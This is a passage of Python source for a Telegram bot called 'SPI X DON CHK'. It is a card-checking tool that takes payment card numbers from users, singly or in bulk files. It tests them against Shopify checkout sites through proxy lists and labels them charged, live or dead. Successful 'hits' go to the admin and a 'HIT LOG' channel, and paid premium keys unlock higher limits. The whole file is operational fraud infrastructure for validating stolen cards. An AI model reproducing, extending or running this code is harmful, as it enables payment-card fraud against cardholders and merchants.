    filename = f"Checker_Result_{chat_id}_{timestamp}.txt"
    async with aiofiles.open(filename, 'w', encoding='utf-8') as f:
        await f.write("=" * 70 + "\n")
        await f.write("⚡💳 SPI X DON CHK — Final Results 💳⚡\n")
        await f.write("=" * 70 + "\n\n")
        await f.write("📊 SUMMARY\n")
        await f.write(f"Total Cards: {results.get('total', 0)}\n")
        await f.write(f"✅ Charged: {len(results.get('charged', []))}\n")
        await f.write(f"🔥 Approved: {len(results.get('approved', []))}\n")
        await f.write(f"❌ Dead: {len(results.get('dead', []))}\n")
        await f.write(f"⚠️ Errors: {error_count}\n")
        await f.write(f"⚠️ API Errors: {api_error_count}\n")
        await f.write(f"⏱️ Time: {hours}h {minutes}m {seconds}s\n")
        await f.write(f"🌐 Gateway: {gateway}\n")
        await f.write(f"💰 Price: ${price}\n")
        await f.write("=" * 70 + "\n\n")
        if results.get('charged'):
            await f.write(f"✅ CHARGED ({len(results.get('charged', []))}):\n")
            await f.write("-" * 70 + "\n")
            for r in results.get('charged', []):
                await f.write(f"{r.get('card', '')} | {r.get('gateway', 'Auto Shopify')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]}\n")
            await f.write("\n")
        if results.get('approved'):
            await f.write(f"🔥 APPROVED ({len(results.get('approved', []))}):\n")
            await f.write("-" * 70 + "\n")
            for r in results.get('approved', []):
                await f.write(f"{r.get('card', '')} | {r.get('gateway', 'Auto Shopify')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]}\n")
            await f.write("\n")
        if results.get('dead'):
            await f.write(f"❌ DEAD ({len(results.get('dead', []))}):\n")
            await f.write("-" * 70 + "\n")
            for r in results.get('dead', []):
                await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]}\n")
            await f.write("\n")
        error_cards = results.get('error_cards', [])
        if error_cards:
            await f.write(f"⚠️ ERRORS ({len(error_cards)}):\n")
            await f.write("-" * 70 + "\n")
            for r in error_cards:
                await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', 'Unknown Error'))[:500]}\n")
    try:
        await bot.send_message(chat_id, premium_emoji(summary), file=filename, parse_mode="html")
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
        try:
            await bot.send_message(chat_id, premium_emoji(summary), file=filename, parse_mode="html")
        except Exception:
            pass
    except Exception as e:
        log.warning(f"Send final error: {e}")
        try:
            await bot.send_message(chat_id, premium_emoji(summary), parse_mode="html")
        except Exception:
            pass
    try:
        os.remove(filename)
    except Exception:
        pass

# ============================================================
# COPY CC
# ============================================================

@bot.on(events.CallbackQuery(pattern=rb"copycc_(.+)"))
async def copycc_handler(event):
    try:
        cc = event.pattern_match.group(1).decode()
        await event.answer("✅ CC Copied!", alert=True)
        await event.reply(premium_emoji(f"<tg-spoiler><code>{cc}</code></tg-spoiler>"), parse_mode='html')
    except Exception:
        await event.answer("❌ Error!", alert=True)

# ============================================================
# CARD FILE BUTTONS
# ============================================================

def _session_key(user_id, msg_id):
    return f"{user_id}_{msg_id}"

async def _card_button(event, kind):
    user_id = event.sender_id
    now = time.time()
    if user_id in last_click and (now - last_click[user_id]) < 30:
        remaining = int(30 - (now - last_click[user_id]))
        await event.answer(f"⏳ Wait {remaining}s", alert=True)
        return
    last_click[user_id] = now
    try:
        msg_id = int(event.data.decode().split("_")[1])
    except Exception:
        await event.answer("❌ Bad button", alert=True)
        return
    session_key = _session_key(user_id, msg_id)
    results = active_sessions.get(session_key, {}).get('results', {})
    cards = results.get(kind, [])
    if not cards:
        await event.answer(f"❌ No {kind} cards yet!", alert=True)
        return
    titles = {"charged": "CHARGED 💎", "approved": "LIVE 🔥", "dead": "DEAD ❌"}
    prefixes = {"charged": "charged", "approved": "live", "dead": "dead"}
    await send_card_file(user_id, cards, titles[kind], prefixes[kind], is_dead=(kind == "dead"))
    await event.answer(f"✅ {len(cards)} {kind} cards sent!", alert=True)

@bot.on(events.CallbackQuery(pattern=b"charged_"))
async def charged_button_handler(event):
    await _card_button(event, "charged")

@bot.on(events.CallbackQuery(pattern=b"live_"))
async def live_button_handler(event):
    await _card_button(event, "approved")

@bot.on(events.CallbackQuery(pattern=b"dead_"))
async def dead_button_handler(event):
    await _card_button(event, "dead")

@bot.on(events.CallbackQuery(pattern=b"stop_"))
async def stop_handler(event):
    user_id = event.sender_id
    try:
        msg_id = int(event.data.decode().split("_")[1])
    except Exception:
        msg_id = event.message_id
    session_key = _session_key(user_id, msg_id)
    await event.answer("🛑 Stopping...", alert=True)
    if session_key in active_sessions:
        active_sessions[session_key]['stopped'] = True
        await asyncio.sleep(0.5)
        try:
            results = active_sessions[session_key].get('results', {})
            await send_final_results(user_id, results)
        except Exception as e:
            log.warning(f"Partial save error: {e}")
        active_sessions.pop(session_key, None)
        try:
            await event.edit(premium_emoji("🛑 <b>Stopped by user.</b>"), parse_mode='html')
        except Exception:
            pass
    else:
        await event.answer("No active session found!", alert=True)

# ============================================================
# VERIFICATION
# ============================================================

async def _user_in_channel(user_id, channel_username):
    if not channel_username:
        return True
    try:
        channel = await bot.get_entity(channel_username)
        try:
            result = await bot(GetParticipantRequest(channel=channel, participant=user_id))
            return isinstance(result.participant, ChannelParticipant)
        except Exception:
            return False
    except Exception:
        return False

async def is_joined_channel(user_id):
    if not CHANNEL_1:
        return True
    return await _user_in_channel(user_id, CHANNEL_1)

async def verify_user(user_id):
    _verified_cache.pop(user_id, None)
    ok1 = await _user_in_channel(user_id, CHANNEL_1)
    ok2 = await _user_in_channel(user_id, CHANNEL_2)
    if ok1 and ok2:
        save_verified(user_id)
        _verified_cache[user_id] = True
        return True
    _verified_cache[user_id] = False
    return False

def require_verified(func):
    async def wrapper(event, *args, **kwargs):
        user_id = event.sender_id
        if is_admin(user_id):
            return await func(event, *args, **kwargs)
        if not CHANNEL_1 and not CHANNEL_2:
            return await func(event, *args, **kwargs)
        if _verified_cache.get(user_id) or await verify_user(user_id):
            return await func(event, *args, **kwargs)
        await event.reply(premium_emoji(f"""<b>⚠️ VERIFICATION REQUIRED</b>
{D_TOP}
Join both channels to continue:
1️⃣ {CHANNEL_1 or '(not set)'}
2️⃣ {CHANNEL_2 or '(not set)'}
{D_MID}
Then tap VERIFY below.
{D_BOT}"""),
        buttons=[
            [Button.url("📣 UPDATES", f"https://t.me/{CHANNEL_1[1:]}")] if CHANNEL_1 else [],
            [Button.url("📊 HIT LOG", f"https://t.me/{CHANNEL_2[1:]}")] if CHANNEL_2 else [],
            [Button.inline("✅ VERIFY NOW", b"verify")],
        ], parse_mode='html')
        return
    return wrapper

@bot.on(events.CallbackQuery(data=b"verify"))
async def verify_handler(event):
    user_id = event.sender_id
    await event.answer("Checking...")
    if await verify_user(user_id):
        await event.edit(premium_emoji("✅ <b>Verified Successfully!</b>\nSend a card or .txt file to continue."), parse_mode='html')
    else:
        await event.answer("❌ Please join both channels first!", alert=True)

# ============================================================
# BAN CHECK
# ============================================================

def ban_check(func):
    async def wrapper(event, *args, **kwargs):
        user_id = event.sender_id
        if is_banned(user_id):
            await event.reply(premium_emoji(f"""<b>🚫 ACCESS DENIED</b>
{D_TOP}
You are banned from using this bot.
Contact <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a> for appeal.
{D_BOT}"""), parse_mode='html')
            return
        return await func(event, *args, **kwargs)
    return wrapper

# ============================================================
# START — redesigned
# ============================================================

@bot.on(events.NewMessage(pattern='/start'))
@ban_check
async def start(event):
    user_id = event.sender_id
    save_user(user_id)
    try:
        sender = await event.get_sender()
        name = sender.first_name or "User"
    except Exception:
        name = "User"
    if await is_joined_channel(user_id) or is_admin(user_id):
        plan = "👑 Admin" if is_admin(user_id) else ("💎 Premium" if is_premium(user_id) else "⭐ Free")
        msg = f"""<b>✦ {BOT_NAME} ✦</b>
<i>{BOT_TAGLINE}</i>
{D_TOP}
<b>👑 User</b>  ➜  {name}
<b>💠 Plan</b>  ➜  {plan}
{D_MID}
<b>📌 QUICK START</b>

<b>💳 Single Check</b>
Send a card directly:
<code>4097580790933573|06|2030|208</code>
or use <code>/cc 4097580790933573|06|2030|208</code>

<b>📋 Bulk Check</b>
Send a <b>.txt</b> file — no command needed.
Premium / Admin only.

<b>📡 Personal Proxies</b>
<code>/myproxiesadd</code> → send a .txt file
Alive proxies added to your list only.

<b>🔑 Premium</b>
<code>/plan</code>  ·  <code>/redeem KEY</code>
{D_BOT}
<b>👑 Owner</b>  ➜  <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""
        buttons = []
        row = []
        if CHANNEL_1:
            row.append(Button.url("📣 UPDATES", f"https://t.me/{CHANNEL_1[1:]}"))
        if CHANNEL_2:
            row.append(Button.url("📊 HIT LOG", f"https://t.me/{CHANNEL_2[1:]}"))
        if row:
            buttons.append(row)
        if PHOTO_URL:
            try:
                await bot.send_file(event.chat_id, file=PHOTO_URL, caption=premium_emoji(msg), buttons=buttons or None, parse_mode='html')
            except Exception:
                await bot.send_message(event.chat_id, premium_emoji(msg), buttons=buttons or None, parse_mode='html')
        else:
            await bot.send_message(event.chat_id, premium_emoji(msg), buttons=buttons or None, parse_mode='html')
    else:
        msg = f"""<b>⚠️ VERIFICATION REQUIRED</b>
{D_TOP}
Join both channels first:
1️⃣ {CHANNEL_1 or '(not set)'}
2️⃣ {CHANNEL_2 or '(not set)'}
{D_BOT}"""
        buttons = []
        if CHANNEL_1:
            buttons.append([Button.url("📣 UPDATES", f"https://t.me/{CHANNEL_1[1:]}")])
        if CHANNEL_2:
            buttons.append([Button.url("📊 HIT LOG", f"https://t.me/{CHANNEL_2[1:]}")])
        buttons.append([Button.inline("✅ VERIFY", b"verify")])
        await bot.send_message(event.chat_id, premium_emoji(msg), buttons=buttons, parse_mode='html')

# ============================================================
# SINGLE CHECK — /cc
# ============================================================

@bot.on(events.NewMessage(pattern=r'^/cc\s+(.+)'))
@ban_check
@require_verified
async def single_cc(event):
    user_id = event.sender_id
    save_user(user_id)
    if not check_limit(user_id):
        await event.reply(premium_emoji(f"""<b>❌ DAILY LIMIT REACHED</b>
{D_TOP}
Free plan: <code>150</code> checks/day.
Upgrade to premium for unlimited.
{D_BOT}"""), parse_mode='html')
        return
    cc_input = event.pattern_match.group(1).strip()
    cards = extract_cc(cc_input)
    if not cards:
        await event.reply(premium_emoji(f"""<b>❌ INVALID FORMAT</b>
{D_TOP}
Use: <code>/cc 4097580790933573|06|2030|208</code>
{D_BOT}"""), parse_mode='html')
        return
    await _do_single_check(event, user_id, cards[0])

# ============================================================
# SINGLE CHECK — bare card (no command)
# ============================================================

@bot.on(events.NewMessage(func=lambda e: e.is_private and e.message and e.message.text and not e.message.text.startswith('/')))
@ban_check
@require_verified
async def bare_card_handler(event):
    user_id = event.sender_id
    save_user(user_id)
    text = (event.message.text or "").strip()
    cards = extract_cc(text)
    if not cards:
        return
    if len(cards) > 1:
        await event.reply(premium_emoji(f"""<b>📋 MULTIPLE CARDS DETECTED</b>
{D_TOP}
Send a <b>.txt</b> file for bulk check,
or send one card at a time.
{D_BOT}"""), parse_mode='html')
        return
    if not check_limit(user_id):
        await event.reply(premium_emoji(f"""<b>❌ DAILY LIMIT REACHED</b>
{D_TOP}
Free plan: <code>150</code> checks/day.
Upgrade to premium for unlimited.
{D_BOT}"""), parse_mode='html')
        return
    await _do_single_check(event, user_id, cards[0])

async def _do_single_check(event, user_id, card):
    sites, proxies = load_sites(), load_proxies()
    if not sites:
        await event.reply(premium_emoji("❌ <b>No sites available.</b>"))
        return
    if not proxies:
        await event.reply(premium_emoji("❌ <b>No proxies available.</b>"))
        return
    status_msg = await event.reply(premium_emoji(f"""<b>⚡ CHECKING</b>
{D_TOP}
<b>💳 Card</b> ➜ <code>{card}</code>
<b>⏳ Status</b> ➜ Processing...
{D_BOT}"""), parse_mode='html')
    try:
        result = await check_card_with_retry(card, sites, proxies, max_retries=8)
        update_daily_usage(user_id)
        bi = await get_bin_info(card)
        if result['status'] in ['Charged', 'Approved']:
            try:
                sender = await event.get_sender()
                username = sender.username or f"user_{user_id}"
            except Exception:
                username = f"user_{user_id}"
            await send_hit_to_user(user_id, result)
            await send_hit_to_channel(user_id, result, username)
            await send_hit_to_admin(result, user_id, result['status'])
        if result['status'] == 'Charged':
            status_emoji, status_text = "💎", "PAID ✅"
        elif result['status'] == 'Approved':
            status_emoji, status_text = "🔥", "LIVE ✅"
        else:
            status_emoji, status_text = "❌", "DEAD ❌"
        response = f"""{status_emoji} <b>RESULT</b> {status_emoji}
{D_TOP}
<b>💳 Card</b>
<tg-spoiler><code>{card}</code></tg-spoiler>
{D_MID}
<b>Status</b>    ➜  {status_emoji} {status_text}
<b>Response</b>  ➜  {result.get('message', 'Unknown')[:80]}
<b>Gateway</b>   ➜  {result.get('gateway', 'Auto Shopify')}
<b>Price</b>     ➜  ${result.get('price', '-')}
<b>Bank</b>      ➜  {bi['bank']}
<b>Country</b>   ➜  {bi['country']} {bi['flag']}
<b>Time</b>      ➜  {get_time()}
{D_BOT}"""
        await status_msg.edit(premium_emoji(response), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ <b>Error:</b> {str(e)[:100]}"), parse_mode='html')

# ============================================================
# ADMIN — /addsites mode
# ============================================================

@bot.on(events.NewMessage(pattern='/addsites'))
async def cmd_addsites(event):
    if not is_admin(event.sender_id):
        return
    _set_mode(event.sender_id, 'addsites')
    await event.reply(premium_emoji(f"""<b>🌐 ADD SITES — MODE ACTIVE</b>
{D_TOP}
Send a <b>.txt</b> file with one URL per line.
Bot will live-check each, keep alive, drop dead.
Saved to global <code>sites.txt</code>.
{D_MID}
⏱ Expires in 10 minutes.
Send any other command to cancel.
{D_BOT}"""), parse_mode='html')

@bot.on(events.NewMessage(pattern='/addproxies'))
async def cmd_addproxies(event):
    if not is_admin(event.sender_id):
        return
    _set_mode(event.sender_id, 'addproxies')
    await event.reply(premium_emoji(f"""<b>📡 ADD PROXIES — MODE ACTIVE</b>
{D_TOP}
Send a <b>.txt</b> file with one proxy per line (<code>ip:port</code>).
Bot will live-check each, keep alive, drop dead.
Saved to global <code>proxy.txt</code>.
{D_MID}
⏱ Expires in 10 minutes.
Send any other command to cancel.
{D_BOT}"""), parse_mode='html')

# ============================================================
# USER — /myproxiesadd mode
# ============================================================

@bot.on(events.NewMessage(pattern='/myproxiesadd'))
@ban_check
@require_verified
async def cmd_myproxiesadd(event):
    user_id = event.sender_id
    _set_mode(user_id, 'myproxies')
    await event.reply(premium_emoji(f"""<b>📡 PERSONAL PROXY ADD — ACTIVE</b>
{D_TOP}
Send a <b>.txt</b> file, one proxy per line (<code>ip:port</code>).
Bot will live-check each, keep alive, drop dead.
Added to <b>your personal list</b> only.
{D_MID}
⏱ Expires in 10 minutes.
Send any other command to cancel.
{D_BOT}"""), parse_mode='html')

# ============================================================
# FILE HANDLER — .txt dispatcher
# ============================================================

@bot.on(events.NewMessage(func=lambda e: e.is_private and e.message and e.message.file and (e.message.file.name or '').endswith('.txt')))
@ban_check
@require_verified
async def txt_file_handler(event):
    user_id = event.sender_id
    save_user(user_id)
    mode = _get_mode(user_id)
    if mode == 'addsites':
        if not is_admin(user_id):
            _clear_mode(user_id)
            return
        _clear_mode(user_id)
        await _handle_add_sites(event, user_id)
        return
    if mode == 'addproxies':
        if not is_admin(user_id):
            _clear_mode(user_id)
            return
        _clear_mode(user_id)
        await _handle_add_proxies(event, user_id, personal=False)
        return
    if mode == 'myproxies':
        _clear_mode(user_id)
        await _handle_add_proxies(event, user_id, personal=True)
        return
    if not is_admin(user_id) and not is_premium(user_id):
        await event.reply(premium_emoji(f"""<b>🔒 PREMIUM ONLY</b>
{D_TOP}
Bulk file check is for premium users only.
{D_BOT}
<b>👑 Contact</b> ➜ <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""), parse_mode='html')
        return
    await _handle_bulk_check(event, user_id)

# ============================================================
# ANY OTHER COMMAND — silent cancel of pending mode
# ============================================================

@bot.on(events.NewMessage(func=lambda e: e.is_private and e.message and e.message.text and e.message.text.startswith('/') and not e.message.file))
async def other_command_cancel(event):
    text = event.message.text.split()[0].lower()
    known = ('/start', '/cc', '/plan', '/redeem', '/key', '/mkey', '/keystats',
             '/addsites', '/addproxies', '/myproxiesadd', '/notice', '/testapis',
             '/ban', '/unban', '/admin', '/apiadd', '/apirm', '/apilist',
             '/sitecheck', '/proxycheck')
    if text in known:
        return
    uid = event.sender_id
    if uid in pending_mode:
        _clear_mode(uid)

# ============================================================
# HANDLERS — addsites / addproxies / bulk
# ============================================================

async def _handle_add_sites(event, user_id):
    status_msg = await event.reply(premium_emoji("📥 <b>Reading sites file...</b>"), parse_mode='html')
    try:
        file_path = await event.message.download_media()
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(file_path)
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ <b>Error:</b> {str(e)[:100]}"), parse_mode='html')
        return
    lines = [ln.strip() for ln in content.splitlines() if ln.strip()]
    urls = []
    for ln in lines:
        if not ln.startswith('http'):
            ln = 'https://' + ln
        urls.append(ln)
    urls = list(dict.fromkeys(urls))
    if not urls:
        await status_msg.edit(premium_emoji("❌ <b>No URLs found in file.</b>"), parse_mode='html')
        return
    await status_msg.edit(premium_emoji(f"""<b>🔄 CHECKING SITES</b>
{D_TOP}
<b>Total</b> ➜ <code>{len(urls)}</code>
<b>Status</b> ➜ Live checking...
{D_BOT}"""), parse_mode='html')
    alive, dead = await fast_site_check(urls)
    existing = load_sites()
    added, skipped = [], 0
    for s in alive:
        if s in existing:
            skipped += 1
        else:
            existing.append(s)
            added.append(s)
    write_lines(SITES_FILE, existing)
    msg = f"""<b>✅ SITES ADDED</b>
{D_TOP}
<b>📄 In file</b>       ➜  <code>{len(urls)}</code>
<b>✅ Alive added</b>   ➜  <code>{len(added)}</code>
<b>❌ Dead dropped</b>  ➜  <code>{dead}</code>
<b>⏭ Already there</b> ➜  <code>{skipped}</code>
{D_MID}
<b>📊 Global sites now</b> ➜ <code>{len(existing)}</code>
{D_BOT}"""
    await status_msg.edit(premium_emoji(msg), parse_mode='html')

async def _handle_add_proxies(event, user_id, personal=False):
    status_msg = await event.reply(premium_emoji("📥 <b>Reading proxies file...</b>"), parse_mode='html')
    try:
        file_path = await event.message.download_media()
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(file_path)
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ <b>Error:</b> {str(e)[:100]}"), parse_mode='html')
        return
    proxies_to_add = list(dict.fromkeys(ln.strip() for ln in content.splitlines() if ln.strip()))
    if not proxies_to_add:
        await status_msg.edit(premium_emoji("❌ <b>No proxies found in file.</b>"), parse_mode='html')
        return
    if len(proxies_to_add) > 1000:
        proxies_to_add = proxies_to_add[:1000]
    await status_msg.edit(premium_emoji(f"""<b>🔄 CHECKING PROXIES</b>
{D_TOP}
<b>Total</b> ➜ <code>{len(proxies_to_add)}</code>
<b>Status</b> ➜ Live checking...
{D_BOT}"""), parse_mode='html')
    alive, dead = [], []
    timeout = aiohttp.ClientTimeout(total=15)
    connector = aiohttp.TCPConnector(limit=40, ssl=False)
    sem = asyncio.Semaphore(20)
    async def _one(p, session):
        async with sem:
            r = await check_proxy(p, session=session)
            return p, r
    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        for i in range(0, len(proxies_to_add), 20):
            batch = proxies_to_add[i:i+20]
            results = await asyncio.gather(*[_one(p, session) for p in batch], return_exceptions=True)
            for item in results:
                if isinstance(item, tuple):
                    p, res = item
                    if isinstance(res, dict) and res.get('alive'):
                        alive.append(p)
                    else:
                        dead.append(p)
                else:
                    dead.append("?")
            try:
                await status_msg.edit(premium_emoji(f"""<b>🔄 CHECKING PROXIES</b>
{D_TOP}
<b>Checked</b> ➜ <code>{min(i+20, len(proxies_to_add))}/{len(proxies_to_add)}</code>
<b>✅ Alive</b> ➜ <code>{len(alive)}</code>
<b>❌ Dead</b>  ➜ <code>{len(dead)}</code>
{D_BOT}"""), parse_mode='html')
            except Exception:
                pass
    if personal:
        added, skipped = 0, 0
        existing = await get_user_proxies(user_id)
        for p in alive:
            if p in existing:
                skipped += 1
            else:
                await add_user_proxy(user_id, p)
                added += 1
        total = len(await get_user_proxies(user_id))
        msg = f"""<b>✅ PERSONAL PROXIES ADDED</b>
{D_TOP}
<b>📄 In file</b>       ➜  <code>{len(proxies_to_add)}</code>
<b>✅ Alive added</b>   ➜  <code>{added}</code>
<b>❌ Dead dropped</b>  ➜  <code>{len(dead)}</code>
<b>⏭ Already there</b> ➜  <code>{skipped}</code>
{D_MID}
<b>📊 Your proxies now</b> ➜ <code>{total}</code>
{D_BOT}"""
    else:
        existing = load_proxies()
        added, skipped = 0, 0
        for p in alive:
            if p in existing:
                skipped += 1
            else:
                existing.append(p)
                added += 1
        write_lines(PROXY_FILE, existing)
        msg = f"""<b>✅ GLOBAL PROXIES ADDED</b>
{D_TOP}
<b>📄 In file</b>       ➜  <code>{len(proxies_to_add)}</code>
<b>✅ Alive added</b>   ➜  <code>{added}</code>
<b>❌ Dead dropped</b>  ➜  <code>{len(dead)}</code>
<b>⏭ Already there</b> ➜  <code>{skipped}</code>
{D_MID}
<b>📊 Global proxies now</b> ➜ <code>{len(existing)}</code>
{D_BOT}"""
    await status_msg.edit(premium_emoji(msg), parse_mode='html')

async def _handle_bulk_check(event, user_id):
    status_msg = None
    try:
        status_msg = await event.reply(premium_emoji("📥 <b>Processing file...</b>"), parse_mode='html')
        file_path = await event.message.download_media()
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
        os.remove(file_path)
        cards = extract_cc(content)
        if not cards:
            await status_msg.edit(premium_emoji("❌ <b>No valid cards found.</b>"), parse_mode='html')
            return
        if is_admin(user_id):
            cards = cards[:100000]
        elif is_premium(user_id):
            cards = cards[:10000]
        else:
            cards = cards[:2000]
        sites, proxies = load_sites(), load_proxies()
        if not sites or not proxies:
            await status_msg.edit(premium_emoji("❌ <b>No sites or proxies available.</b>"), parse_mode='html')
            return
        await status_msg.edit(premium_emoji(f"""<b>⚡ STARTING BULK CHECK</b>
{D_TOP}
<b>📊 Cards</b> ➜ <code>{len(cards)}</code>
<b>🌐 Sites</b> ➜ <code>{len(sites)}</code>
<b>📡 Proxies</b> ➜ <code>{len(proxies)}</code>
{D_BOT}"""), parse_mode='html')
        results = {
            'charged': [], 'approved': [], 'dead': [], 'error_cards': [],
            'api_errors': 0, 'total': len(cards), 'checked': 0, 'start_time': time.time(),
        }
        session_key = f"{user_id}_{status_msg.id}"
        active_sessions[session_key] = {'stopped': False, 'results': results}
        for i, card in enumerate(cards):
            if active_sessions.get(session_key, {}).get('stopped', False):
                break
            result = await check_card_with_retry(card, sites, proxies, max_retries=8)
            results['checked'] += 1
            results['last_result'] = result
            if result['status'] == 'Charged':
                results['charged'].append(result)
                await send_hit_to_user(user_id, result)
                await send_hit_to_admin(result, user_id, 'Charged')
            elif result['status'] == 'Approved':
                results['approved'].append(result)
                await send_hit_to_user(user_id, result)
                await send_hit_to_admin(result, user_id, 'Approved')
            elif result['status'] == 'Dead':
                results['dead'].append(result)
            else:
                results['error_cards'].append(result)
                results['api_errors'] += 1
            if i % 10 == 0 or i == len(cards) - 1:
                await update_progress(user_id, status_msg.id, results, results['checked'], "User")
        elapsed = int(time.time() - results['start_time'])
        mins, secs = elapsed // 60, elapsed % 60
        final = f"""<b>✅ CHECK COMPLETE</b>
{D_TOP}
<b>📊 Total</b>     ➜  <code>{results['total']}</code>
<b>⏱ Time</b>      ➜  <code>{mins}m {secs}s</code>
{D_MID}
<b>💎 Charged</b>   ➜  <code>{len(results['charged'])}</code>
<b>🔥 Live</b>      ➜  <code>{len(results['approved'])}</code>
<b>❌ Dead</b>      ➜  <code>{len(results['dead'])}</code>
<b>⚠️ Errors</b>    ➜  <code>{len(results['error_cards'])}</code>
{D_BOT}"""
        try:
            await status_msg.edit(premium_emoji(final), parse_mode='html')
        except Exception:
            pass
        await send_final_results(user_id, results)
        active_sessions.pop(session_key, None)
    except Exception as e:
        log.warning(f"_handle_bulk_check error: {e}")
        try:
            if status_msg:
                await status_msg.edit(premium_emoji(f"❌ <b>Error:</b> {str(e)[:100]}"), parse_mode='html')
        except Exception:
            pass

# ============================================================
# PLAN / REDEEM / KEYS
# ============================================================

@bot.on(events.NewMessage(pattern='/plan'))
@ban_check
async def plan_cmd(event):
    user_id = event.sender_id
    if is_admin(user_id):
        plan, expiry = "👑 ADMIN - UNLIMITED", "∞ Lifetime"
    elif is_premium(user_id):
        plan = "💎 PREMIUM"
        exp = premium_expiry(user_id)
        expiry = exp.strftime("%Y-%m-%d %H:%M:%S") if exp else "Active"
    else:
        plan, expiry = "⭐ FREE", "N/A"
    usage = get_daily_usage(user_id)
    msg = f"""<b>📊 YOUR PLAN</b>
{D_TOP}
<b>💠 Plan</b>       ➜  {plan}
<b>⏳ Expiry</b>     ➜  <code>{expiry}</code>
<b>📈 Usage today</b> ➜  <code>{usage}/150</code>
{D_BOT}"""
    await event.reply(premium_emoji(msg), parse_mode='html')

@bot.on(events.NewMessage(pattern='/redeem'))
@ban_check
async def redeem_cmd(event):
    user_id = event.sender_id
    parts = event.message.text.split()
    if len(parts) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/redeem KEY</code>"), parse_mode='html')
        return
    key = parts[1].strip().upper()
    result = redeem_multi_device_key(key, user_id)
    if result == "success":
        await event.reply(premium_emoji(f"""<b>🎉 PREMIUM ACTIVATED</b>
{D_TOP}
<b>💎 Status</b>  ➜  PREMIUM ACTIVE
<b>👤 User</b>    ➜  <code>{user_id}</code>
{D_MID}
<b>✅ Benefits</b>
• Unlimited Checks
• No Daily Limit
• Bulk File Support
{D_BOT}"""), parse_mode='html')
        return
    if result == "device_limit_reached":
        await event.reply(premium_emoji("❌ <b>Device limit reached for this key.</b>"))
        return
    if result == "used":
        await event.reply(premium_emoji("❌ <b>Key already used by you.</b>"))
        return
    lines = read_lines(KEYS_FILE)
    new_lines = []
    found = False
    for line in lines:
        if '|' in line:
            k, days = line.split('|', 1)
            if k.strip().upper() == key:
                found = True
                try:
                    expiry = datetime.now() + timedelta(days=int(days.strip()))
                    premium_lines = read_lines(PREMIUM_FILE)
                    premium_lines.append(f"{user_id}|{expiry.strftime('%Y-%m-%d %H:%M:%S')}")
                    write_lines(PREMIUM_FILE, premium_lines)
                except Exception:
                    found = False
                    new_lines.append(line)
            else:
                new_lines.append(line)
        else:
            new_lines.append(line)
    if found:
        write_lines(KEYS_FILE, new_lines)
        await event.reply(premium_emoji(f"""<b>🎉 PREMIUM ACTIVATED</b>
{D_TOP}
<b>💎 Status</b>  ➜  PREMIUM ACTIVE
<b>👤 User</b>    ➜  <code>{user_id}</code>
{D_MID}
<b>✅ Benefits</b>
• Unlimited Checks
• No Daily Limit
• Bulk File Support
{D_BOT}"""), parse_mode='html')
    else:
        if result == "already_premium":
            await event.reply(premium_emoji("⚠️ <b>You are already premium.</b>"))
        else:
            await event.reply(premium_emoji(f"""<b>❌ INVALID KEY</b>
{D_TOP}
Key not found or already used.
{D_BOT}
<b>👑 Contact</b> ➜ <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/key\s+(\d+)\s+(\d+)'))
async def gen_keys_cmd(event):
    if not is_admin(event.sender_id):
        return
    count = int(event.pattern_match.group(1))
    days = int(event.pattern_match.group(2))
    if count <= 0 or days <= 0:
        await event.reply(premium_emoji("❌ Count and days must be positive."))
        return
    if count > 1000:
        await event.reply(premium_emoji("❌ Max 1000 keys per batch."))
        return
    keys = []
    for _ in range(count):
        rand = ''.join(secrets.choice(string.ascii_uppercase + string.digits) for _ in range(8))
        keys.append(f"SPIXDON-{rand}|{days}")
    with open(KEYS_FILE, "a") as f:
        for k in keys:
            f.write(k + "\n")
    filename = f"keys_{int(time.time())}.txt"
    with open(filename, "w") as f:
        f.write("\n".join(k.split("|")[0] for k in keys))
    await event.reply(premium_emoji(f"""<b>🔑 KEYS GENERATED</b>
{D_TOP}
<b>Count</b> ➜ <code>{count}</code>
<b>Days</b>  ➜ <code>{days}</code>
{D_BOT}"""), file=filename, parse_mode='html')
    os.remove(filename)

@bot.on(events.NewMessage(pattern=r'^/mkey\s+(\d+)\s+(\d+)'))
async def gen_multi_key_cmd(event):
    if not is_admin(event.sender_id):
        return
    days = int(event.pattern_match.group(1))
    limit = int(event.pattern_match.group(2))
    if days <= 0 or limit <= 0:
        await event.reply(premium_emoji("❌ Days and limit must be positive."))
        return
    key = generate_multi_device_key(days, limit)
    await event.reply(premium_emoji(f"""<b>🔐 MULTI-DEVICE KEY</b>
{D_TOP}
<b>🔑 Key</b>     ➜  <code>{key}</code>
<b>💎 Days</b>    ➜  <code>{days}</code>
<b>📱 Devices</b> ➜  <code>{limit}</code>
{D_BOT}
Redeem: <code>/redeem {key}</code>"""), parse_mode='html')

@bot.on(events.NewMessage(pattern='/keystats'))
async def key_stats_cmd(event):
    if not is_admin(event.sender_id):
        return
    parts = event.message.text.split()
    if len(parts) < 2:
        await event.reply(premium_emoji("Usage: <code>/keystats KEY</code>"), parse_mode='html')
        return
    key = parts[1].strip()
    key_info = get_key_info(key)
    if not key_info:
        await event.reply(premium_emoji("❌ Key not found."))
        return
    devices_used = key_info.get('used', 0)
    device_limit = key_info.get('limit', 0) or 1
    days = key_info.get('days', 0)
    created = key_info.get('created', 'Unknown')
    users_list = key_info.get('users', [])
    progress = "🟢" * devices_used + "⚪" * max(0, device_limit - devices_used)
